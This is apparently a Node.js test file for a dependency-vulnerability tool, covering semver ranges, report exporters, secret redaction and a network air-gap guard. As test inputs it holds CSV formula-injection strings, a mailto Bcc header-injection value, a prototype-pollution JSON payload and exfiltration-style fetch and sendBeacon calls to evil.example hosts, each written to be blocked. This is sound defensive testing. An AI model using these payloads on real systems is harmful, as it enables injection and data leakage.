import assert from 'node:assert/strict';
import test from 'node:test';

import {
  compareVersions,
  extractFixedVersionFromEvents,
  isVersionAffectedByRange,
} from '../src/lib/semver.ts';
import {
  buildCycloneDxSbomVexPayload,
  buildIssueMarkdownForFinding,
  buildMailtoSummaryUrl,
  buildSarifReportPayload,
  buildThresholdSummaryText,
  cycloneDxRating,
  escapeMarkdownCell,
  sanitizeCsvCell,
} from '../src/lib/exporters.ts';
import { cvssSourceLabel } from '../src/lib/cvss.ts';
import {
  AirGapBlockedError,
  clearNetworkAuditLog,
  getNetworkAuditLog,
  installFetchAirGapGuard,
  setNetworkModeGuard,
} from '../src/lib/network-guard.ts';
import { parseSafeWasmPackageArray } from '../src/lib/wasm-bridge.ts';
import { sanitizeErrorMessage } from '../src/lib/sanitize.ts';

function makeSampleFinding(overrides = {}) {
  return {
    id: 'finding-log4j-1',
    cveId: 'CVE-2021-44228',
    advisoryId: 'GHSA-jfh8-c2jp-5v3q',
    advisorySource: 'OSV_LIVE',
    title: 'Apache Log4j2 Remote Code Execution',
    summary: 'JNDI lookup allows remote code execution in Log4j2.',
    packageName: 'org.apache.logging.log4j:log4j-core',
    ecosystem: 'Maven',
    scope: 'runtime',
    severity: 'CRITICAL',
    cvssScore: 10.0,
    epssScore: 0.975,
    epssPercentile: 99,
    cweIds: ['CWE-502', 'CWE-917'],
    owaspCategory: 'A06:2021',
    owaspName: 'Vulnerable and Outdated Components',
    owaspAsvs: 'ASVS V14.2',
    lifecycleState: 'ACTIVE_VIT',
    manifestVersion: '2.14.1',
    artifactVersion: '2.14.1',
    fixedVersion: '2.17.1',
    manifestSource: 'pom.xml',
    artifactSource: 'jfrog-xray.csv',
    firstFoundAt: '2026-01-10',
    agingDays: 45,
    slaDueDate: '2026-01-24',
    fixEffort: 'MINOR_UPGRADE',
    references: [{ type: 'ADVISORY', url: 'https://nvd.nist.gov/vuln/detail/CVE-2021-44228' }],
    ...overrides,
  };
}

// ---------------------------------------------------------------------------
// 1. SemVer Comparator & OSV Range Evaluation (P0)
// ---------------------------------------------------------------------------
test('semver: compareVersions handles numeric, pre-release, Maven suffixes, and operators', () => {
  // Numeric vs lexicographic ordering
  assert.equal(compareVersions('1.10.0', '1.2.0'), 1);
  assert.equal(compareVersions('1.2.0', '1.10.0'), -1);
  assert.equal(compareVersions('2.0', '2.0.0'), 0);

  // Pre-release precedence (release > pre-release)
  assert.equal(compareVersions('2.0.0', '2.0.0-beta.1'), 1);
  assert.equal(compareVersions('2.0.0-beta.1', '2.0.0'), -1);
  assert.ok(compareVersions('2.0.0-alpha', '2.0.0-beta') < 0);

  // Maven & Go normalization + range prefixes
  assert.equal(compareVersions('4.1.100.Final', '4.1.100'), 0);
  assert.equal(compareVersions('5.3.30.RELEASE', '5.3.30-RELEASE'), 0);
  assert.equal(compareVersions('v1.22.4', '1.22.4'), 0);
  assert.equal(compareVersions('^18.2.0', '>=18.2.0'), 0);
  assert.equal(compareVersions('~1.4.2', '1.4.1'), 1);
});

test('semver: isVersionAffectedByRange evaluates introduced, fixed, last_affected, and re-introduction', () => {
  const simpleRange = [{ introduced: '0' }, { fixed: '2.17.1' }];
  assert.equal(isVersionAffectedByRange('2.14.1', simpleRange), true);
  assert.equal(isVersionAffectedByRange('2.17.1', simpleRange), false);
  assert.equal(isVersionAffectedByRange('2.18.0', simpleRange), false);

  // Inclusive last_affected boundary
  const lastAffectedRange = [{ introduced: '1.0.0' }, { last_affected: '1.4.2' }];
  assert.equal(isVersionAffectedByRange('0.9.9', lastAffectedRange), false);
  assert.equal(isVersionAffectedByRange('1.0.0', lastAffectedRange), true);
  assert.equal(isVersionAffectedByRange('1.4.2', lastAffectedRange), true);
  assert.equal(isVersionAffectedByRange('1.4.3', lastAffectedRange), false);

  // Multi-interval re-introduction (fixed in 1.5.0, regressed in 2.0.0, fixed again in 2.1.0)
  const multiRange = [
    { introduced: '1.0.0' },
    { fixed: '1.5.0' },
    { introduced: '2.0.0' },
    { fixed: '2.1.0' },
  ];
  assert.equal(isVersionAffectedByRange('1.2.0', multiRange), true);
  assert.equal(isVersionAffectedByRange('1.5.0', multiRange), false);
  assert.equal(isVersionAffectedByRange('1.9.9', multiRange), false);
  assert.equal(isVersionAffectedByRange('2.0.0', multiRange), true);
  assert.equal(isVersionAffectedByRange('2.0.5', multiRange), true);
  assert.equal(isVersionAffectedByRange('2.1.0', multiRange), false);
});

test('semver: extractFixedVersionFromEvents returns highest patched version or undefined', () => {
  assert.equal(
    extractFixedVersionFromEvents([
      { introduced: '0' },
      { fixed: '1.2.0' },
      { introduced: '1.5.0' },
      { fixed: '1.10.0' },
      { fixed: '1.9.9' },
    ]),
    '1.10.0'
  );
  assert.equal(extractFixedVersionFromEvents([{ introduced: '0' }]), undefined);
});

// ---------------------------------------------------------------------------
// 2. Exporters: CSV Injection, Markdown Escaping, Mailto, SARIF, CycloneDX (P0)
// ---------------------------------------------------------------------------
test('exporters: sanitizeCsvCell neutralizes OWASP formula injection, BOM, control chars, and quoting', () => {
  assert.equal(sanitizeCsvCell('=CMD|\' /C calc\'!A0'), `"'=CMD|' /C calc'!A0"`.replace(/^"|"$/g, ''));
  assert.ok(sanitizeCsvCell('=HYPERLINK("http://evil")').startsWith(`"'=HYPERLINK`));
  assert.equal(sanitizeCsvCell('+2+3'), "'+2+3");
  assert.equal(sanitizeCsvCell('-1+1'), "'-1+1");
  assert.equal(sanitizeCsvCell('@SUM(A1:A2)'), "'@SUM(A1:A2)");
  assert.equal(sanitizeCsvCell('|calc'), "'|calc");
  assert.equal(sanitizeCsvCell('\uFEFF   =1+1'), "'=1+1");
  assert.equal(sanitizeCsvCell('hello, "world"\nline2'), '"hello, ""world"" line2"');
  assert.equal(sanitizeCsvCell('safe\x00text\x1F'), 'safetext');
  assert.equal(sanitizeCsvCell(null), '');
});

test('exporters: escapeMarkdownCell and buildIssueMarkdownForFinding neutralize injected markdown', () => {
  assert.equal(
    escapeMarkdownCell('pkg|[click](https://evil.example)`code`\nnewline'),
    'pkg\\|\\[click\\](https://evil.example)\\`code\\` newline'
  );

  const finding = makeSampleFinding({
    packageName: 'evil|pkg[link](https://bad)',
    vitRecord: {
      vitNumber: 'VIT0012345',
      configurationItem: 'prod|ci',
      assignmentGroup: 'AppSec[Team]',
      state: 'Open',
    },
    manifestDiff: {
      filename: 'pom.xml',
      before: '<version>2.14.1</version>',
      after: '<version>2.17.1</version>',
    },
  });

  const ghMd = buildIssueMarkdownForFinding(finding, 'github', {
    findingId: finding.id,
    status: 'IN_PROGRESS',
    note: 'Patching in sprint 12 | [ref](https://internal)',
    updatedAt: '2026-02-01T00:00:00Z',
  });
  assert.ok(ghMd.startsWith('## Security Advisory Remediation:'));
  assert.ok(ghMd.includes('evil\\|pkg\\[link\\](https://bad)'));
  assert.ok(ghMd.includes('prod\\|ci'));
  assert.ok(ghMd.includes('```diff\n- <version>2.14.1</version>\n+ <version>2.17.1</version>\n```'));
  assert.ok(ghMd.includes('### Triage Notes (IN_PROGRESS)'));

  const adoMd = buildIssueMarkdownForFinding(finding, 'ado');
  assert.ok(adoMd.startsWith('### Security Work Item:'));
});

test('exporters: buildThresholdSummaryText and buildMailtoSummaryUrl filter, sanitize recipient, and cap length', () => {
  const kevLowCvss = makeSampleFinding({
    id: 'f-kev-low',
    cveId: 'CVE-2026-0001',
    cvssScore: 6.5,
    severity: 'MEDIUM',
    kevEntry: {
      cveID: 'CVE-2026-0001',
      vendorProject: 'Example',
      product: 'Demo',
      vulnerabilityName: 'Demo KEV',
      dateAdded: '2026-01-01',
      shortDescription: 'Known exploited',
      requiredAction: 'Patch',
      dueDate: '2026-01-21',
      knownRansomwareCampaignUse: 'Known',
    },
  });
  const lowNonKev = makeSampleFinding({
    id: 'f-low',
    cveId: 'CVE-2026-0002',
    cvssScore: 4.3,
    severity: 'MEDIUM',
  });

  const summary = buildThresholdSummaryText([kevLowCvss, lowNonKev], 8.0, 'Payments API');
  assert.ok(summary.includes('Total High-Risk Findings: 1 | CISA KEV: 1'));
  assert.ok(summary.includes('CVE-2026-0001'));
  assert.ok(!summary.includes('CVE-2026-0002'));

  // Recipient header injection & spaces stripped
  const mailto = buildMailtoSummaryUrl([kevLowCvss], 8.0, 'sec@example.com\r\nBcc:evil@bad.test ');
  const recipientPart = mailto.split('?')[0];
  assert.equal(recipientPart, 'mailto:sec%40example.comBcc%3Aevil%40bad.test');
  assert.ok(!recipientPart.includes('%0D'));
  assert.ok(!recipientPart.includes('%0A'));

  // Long body truncation (>1500 chars)
  const manyFindings = Array.from({ length: 20 }, (_, i) =>
    makeSampleFinding({
      id: `f-${i}`,
      cveId: `CVE-2026-${1000 + i}`,
      packageName: `org.example.very-long-package-name-for-truncation-verification-${i}`,
      cvssScore: 9.8,
    })
  );
  const longMailto = buildMailtoSummaryUrl(manyFindings, 8.0, 'team@example.com');
  const decodedBody = decodeURIComponent(longMailto.split('&body=')[1]);
  assert.ok(decodedBody.length <= 1560);
  assert.ok(decodedBody.includes('Download full Summary Report .md'));
});

test('exporters: buildSarifReportPayload produces valid SARIF 2.1.0 with deduplicated rules and severity mapping', () => {
  const f1 = makeSampleFinding({ id: 'f1', cveId: 'CVE-2021-44228', severity: 'CRITICAL', cvssScore: 10.0 });
  const f2 = makeSampleFinding({
    id: 'f2',
    cveId: 'CVE-2021-44228',
    severity: 'MEDIUM',
    cvssScore: 5.3,
    manifestSource: 'sub/pom.xml',
  });
  const f3 = makeSampleFinding({
    id: 'f3',
    cveId: 'CVE-2025-9999',
    severity: 'LOW',
    cvssScore: 2.1,
  });

  const sarif = buildSarifReportPayload([f1, f2, f3], {
    f1: { findingId: 'f1', status: 'IN_PROGRESS', owner: 'Alice', note: 'Upgrading', updatedAt: '2026-02-01' },
  });

  assert.equal(sarif.version, '2.1.0');
  assert.equal(sarif.$schema, 'https://json.schemastore.org/sarif-2.1.0.json');
  const run = sarif.runs[0];
  assert.equal(run.tool.driver.name, 'VulnLens');
  // 2 unique rules (f1 & f2 share CVE-2021-44228)
  assert.equal(run.tool.driver.rules.length, 2);
  assert.equal(run.results.length, 3);
  assert.equal(run.results[0].level, 'error');
  assert.equal(run.results[0].properties.triageStatus, 'IN_PROGRESS');
  assert.equal(run.results[0].properties.triageOwner, 'Alice');
  assert.equal(run.results[1].level, 'warning');
  assert.equal(run.results[2].level, 'note');
});

test('exporters: buildCycloneDxSbomVexPayload builds CycloneDX 1.5 with normalized PURLs and VEX states', () => {
  const packages = [
    {
      id: 'p1',
      ecosystem: 'Maven',
      name: 'org.apache.logging.log4j:log4j-core',
      version: '2.14.1',
      scope: 'runtime',
      sourceFile: 'pom.xml',
      sourceType: 'pom.xml',
    },
    {
      id: 'p2',
      ecosystem: 'Docker',
      name: 'alpine',
      version: '3.18',
      scope: 'runtime',
      sourceFile: 'Dockerfile',
      sourceType: 'Dockerfile',
    },
    {
      id: 'p3',
      ecosystem: 'NuGet',
      name: 'Newtonsoft.Json',
      version: '13.0.1',
      scope: 'dev',
      sourceFile: 'App.csproj',
      sourceType: 'csproj',
    },
  ];
  const findings = [
    makeSampleFinding({ id: 'f-mit', cweIds: ['CWE-502', 'CWE-917'] }),
    makeSampleFinding({ id: 'f-fp', cveId: 'CVE-2025-1111', ecosystem: 'NuGet', packageName: 'Newtonsoft.Json' }),
  ];

  const cdx = buildCycloneDxSbomVexPayload(packages, findings, {
    'f-mit': { findingId: 'f-mit', status: 'MITIGATED', note: 'Patched in PR #42', updatedAt: '2026-02-01' },
    'f-fp': { findingId: 'f-fp', status: 'FALSE_POSITIVE', note: 'Dev-only test fixture', updatedAt: '2026-02-01' },
  });

  assert.equal(cdx.bomFormat, 'CycloneDX');
  assert.equal(cdx.specVersion, '1.5');
  assert.equal(cdx.components.length, 3);
  assert.equal(cdx.components[0].purl, 'pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1');
  assert.equal(cdx.components[0].type, 'library');
  assert.equal(cdx.components[1].type, 'container');
  assert.equal(cdx.components[1].purl, 'pkg:docker/alpine@3.18');
  assert.equal(cdx.components[2].scope, 'optional');
  assert.equal(cdx.components[2].purl, 'pkg:nuget/Newtonsoft.Json@13.0.1');

  assert.equal(cdx.vulnerabilities.length, 2);
  assert.deepEqual(cdx.vulnerabilities[0].cwes, [502, 917]);
  assert.equal(cdx.vulnerabilities[0].analysis.state, 'resolved');
  assert.equal(cdx.vulnerabilities[1].analysis.state, 'false_positive');
});

test('exporters: VEX ratings name the CVSS version the score really came from', () => {
  const v4 = 'CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N';
  const v31 = 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H';
  const base = { severity: 'CRITICAL', cvssScore: 9.3 };
  assert.deepEqual(cycloneDxRating({ ...base, cvssSource: 'CVSS_VECTOR', cvssVector: v4 }), {
    score: 9.3,
    severity: 'critical',
    method: 'CVSSv4',
    vector: v4,
  });
  assert.equal(cycloneDxRating({ ...base, cvssSource: 'CVSS_VECTOR', cvssVector: v31 }).method, 'CVSSv31');
  assert.equal(
    cycloneDxRating({ ...base, cvssSource: 'CVSS_VECTOR', cvssVector: 'CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H' }).method,
    'CVSSv3'
  );
  // A bare advisory score or an estimate is not a computed CVSS score.
  assert.deepEqual(cycloneDxRating({ ...base, cvssSource: 'OSV_SCORE' }), { score: 9.3, severity: 'critical', method: 'other' });
  assert.equal(cycloneDxRating({ ...base, cvssSource: 'ESTIMATED' }).method, 'other');
  assert.equal(cycloneDxRating({ ...base, cvssSource: 'ESTIMATED', cvssVector: v4 }).method, 'other');
});

test('cvss: source label says whether a score was computed, given, or estimated', () => {
  assert.equal(cvssSourceLabel({ cvssSource: 'CVSS_VECTOR', cvssVector: 'CVSS:4.0/AV:N' }), 'CVSS v4.0');
  assert.equal(cvssSourceLabel({ cvssSource: 'CVSS_VECTOR', cvssVector: 'CVSS:3.1/AV:N' }), 'CVSS v3.1');
  assert.equal(cvssSourceLabel({ cvssSource: 'CVSS_VECTOR', cvssVector: 'AV:N' }), 'From vector');
  assert.equal(cvssSourceLabel({ cvssSource: 'OSV_SCORE' }), 'Score from advisory');
  assert.equal(cvssSourceLabel({ cvssSource: 'ESTIMATED' }), 'Estimated');
  assert.equal(cvssSourceLabel({}), 'Estimated');
});

// ---------------------------------------------------------------------------
// 3. WASM Bridge Validation & ErrorBoundary Message Scrubbing (P0 Hardening)
// ---------------------------------------------------------------------------
test('wasm-bridge: parseSafeWasmPackageArray strips prototype pollution and drops invalid shapes', () => {
  const maliciousJson = JSON.stringify([
    {
      id: 'ok-1',
      ecosystem: 'Maven',
      name: 'org.springframework:spring-core',
      version: '5.3.20',
      scope: 'runtime',
      sourceFile: 'pom.xml',
      sourceType: 'pom.xml',
      lineNumber: 42.7,
    },
    // Malformed / unknown ecosystem should be dropped
    { ecosystem: 'UnknownEco', name: 'bad', version: '1.0', sourceFile: 'x', sourceType: 'pom.xml' },
    // Missing name should be dropped
    { ecosystem: 'npm', name: '   ', version: '1.0', sourceFile: 'package.json', sourceType: 'package.json' },
  ]).replace(
    '"id":"ok-1"',
    '"id":"ok-1","__proto__":{"pollutedWasm":true},"constructor":{"bad":true}'
  );

  const parsed = parseSafeWasmPackageArray(maliciousJson);
  assert.ok(Array.isArray(parsed));
  assert.equal(parsed.length, 1);
  assert.equal(parsed[0].name, 'org.springframework:spring-core');
  assert.equal(parsed[0].lineNumber, 42);
  assert.equal(({}).pollutedWasm, undefined);

  assert.equal(parseSafeWasmPackageArray('{"not":"an-array"}'), null);
  assert.equal(parseSafeWasmPackageArray('{broken-json'), null);
  assert.equal(parseSafeWasmPackageArray(''), null);
});

test('sanitize: sanitizeErrorMessage redacts tokens, auth headers, query params, and oversized dumps', () => {
  const secretErr =
    'Request failed for https://api.github.com/repos/org/app?access_token=secret123 with Bearer eyJhbGciOiJIUzI1NiJ9.payload.sig and ghp_1234567890abcdef12345';
  const scrubbed = sanitizeErrorMessage(secretErr);
  assert.ok(!scrubbed.includes('secret123'));
  assert.ok(!scrubbed.includes('eyJhbGciOiJIUzI1NiJ9'));
  assert.ok(!scrubbed.includes('ghp_1234567890abcdef12345'));
  assert.ok(scrubbed.includes('[REDACTED_QUERY]'));
  assert.ok(scrubbed.includes('[REDACTED_AUTH]'));
  assert.ok(scrubbed.includes('[REDACTED_TOKEN]'));

  const hugeDump = `Parse error: {${'a'.repeat(120)}} extra ${'x'.repeat(250)}`;
  const truncated = sanitizeErrorMessage(hugeDump);
  assert.ok(truncated.includes('[REDACTED_PAYLOAD]'));
  assert.ok(truncated.length <= 180);
  assert.ok(truncated.endsWith('...'));

  assert.equal(sanitizeErrorMessage(''), 'An unexpected client-side error occurred.');
  assert.equal(sanitizeErrorMessage(undefined), 'An unexpected client-side error occurred.');
});

// ---------------------------------------------------------------------------
// 4. Network Guard Browser-Layer Monkey-Patching: fetch, XHR, sendBeacon (P0)
// ---------------------------------------------------------------------------
test('network-guard: installFetchAirGapGuard enforces Air-Gap and host allowlist across fetch, XHR, and sendBeacon', async () => {
  const prevWindowDescriptor = Object.getOwnPropertyDescriptor(globalThis, 'window');
  const prevXhrDescriptor = Object.getOwnPropertyDescriptor(globalThis, 'XMLHttpRequest');
  const navObj = globalThis.navigator;
  const prevBeaconDescriptor = navObj ? Object.getOwnPropertyDescriptor(navObj, 'sendBeacon') : undefined;

  const nativeFetchCalls = [];
  const nativeXhrOpens = [];
  const nativeBeaconCalls = [];

  const mockNativeFetch = async (input, init) => {
    nativeFetchCalls.push({ input, init });
    return new Response(JSON.stringify({ ok: true }), { status: 200 });
  };

  class MockXMLHttpRequest {
    open(method, url) {
      nativeXhrOpens.push({ method, url: String(url) });
    }
  }

  const mockWindow = {
    location: { origin: 'https://vulnlens.local' },
    fetch: mockNativeFetch,
  };

  try {
    Object.defineProperty(globalThis, 'window', {
      value: mockWindow,
      configurable: true,
      writable: true,
    });
    Object.defineProperty(globalThis, 'XMLHttpRequest', {
      value: MockXMLHttpRequest,
      configurable: true,
      writable: true,
    });
    if (navObj) {
      Object.defineProperty(navObj, 'sendBeacon', {
        value: (url, data) => {
          nativeBeaconCalls.push({ url: String(url), data });
          return true;
        },
        configurable: true,
        writable: true,
      });
    }

    clearNetworkAuditLog();
    setNetworkModeGuard('AIR_GAPPED');
    installFetchAirGapGuard();

    // 1. AIR_GAPPED blocks external fetch, XHR, and sendBeacon
    await assert.rejects(
      () => globalThis.window.fetch('https://api.osv.dev/v1/querybatch', { method: 'POST', body: '{}' }),
      AirGapBlockedError
    );
    assert.throws(
      () => new globalThis.XMLHttpRequest().open('GET', 'https://api.osv.dev/v1/vulns/GHSA-1234'),
      AirGapBlockedError
    );
    if (navObj) {
      assert.equal(navObj.sendBeacon('https://telemetry.evil.example/collect', 'leak'), false);
    }
    assert.equal(nativeFetchCalls.length, 0);
    assert.equal(nativeXhrOpens.length, 0);
    assert.equal(nativeBeaconCalls.length, 0);

    // 2. LIVE_OSV allows allowlisted fetch/XHR, blocks non-allowlisted hosts, and still blocks all external sendBeacon
    setNetworkModeGuard('LIVE_OSV');

    await assert.rejects(
      () => globalThis.window.fetch('https://evil.example/exfiltrate', { method: 'POST', body: 'data' }),
      AirGapBlockedError
    );
    assert.throws(
      () => new globalThis.XMLHttpRequest().open('GET', 'https://evil.example/exfiltrate'),
      AirGapBlockedError
    );

    const res = await globalThis.window.fetch('https://api.osv.dev/v1/querybatch', {
      method: 'POST',
      body: JSON.stringify({ queries: [] }),
    });
    assert.equal(res.status, 200);
    assert.equal(nativeFetchCalls.length, 1);
    assert.equal(nativeFetchCalls[0].init.credentials, 'omit');
    assert.equal(nativeFetchCalls[0].init.referrerPolicy, 'no-referrer');

    new globalThis.XMLHttpRequest().open('GET', 'https://api.osv.dev/v1/vulns/GHSA-1234');
    assert.equal(nativeXhrOpens.length, 1);

    if (navObj) {
      // External sendBeacon must remain blocked even in LIVE_OSV
      assert.equal(navObj.sendBeacon('https://api.osv.dev/v1/querybatch', 'beacon'), false);
      assert.equal(nativeBeaconCalls.length, 0);
      // Same-origin sendBeacon is permitted
      assert.equal(navObj.sendBeacon('/local-health', 'ok'), true);
      assert.equal(nativeBeaconCalls.length, 1);
    }

    const audit = getNetworkAuditLog();
    assert.ok(audit.some((e) => e.status === 'BLOCKED_AIRGAP' && e.method === 'BEACON'));
    assert.ok(audit.some((e) => e.status === 'ALLOWED_OSV'));
  } finally {
    setNetworkModeGuard('AIR_GAPPED');
    clearNetworkAuditLog();
    if (prevWindowDescriptor) {
      Object.defineProperty(globalThis, 'window', prevWindowDescriptor);
    } else {
      delete globalThis.window;
    }
    if (prevXhrDescriptor) {
      Object.defineProperty(globalThis, 'XMLHttpRequest', prevXhrDescriptor);
    } else {
      delete globalThis.XMLHttpRequest;
    }
    if (navObj) {
      if (prevBeaconDescriptor) {
        Object.defineProperty(navObj, 'sendBeacon', prevBeaconDescriptor);
      } else {
        delete navObj.sendBeacon;
      }
    }
  }
});
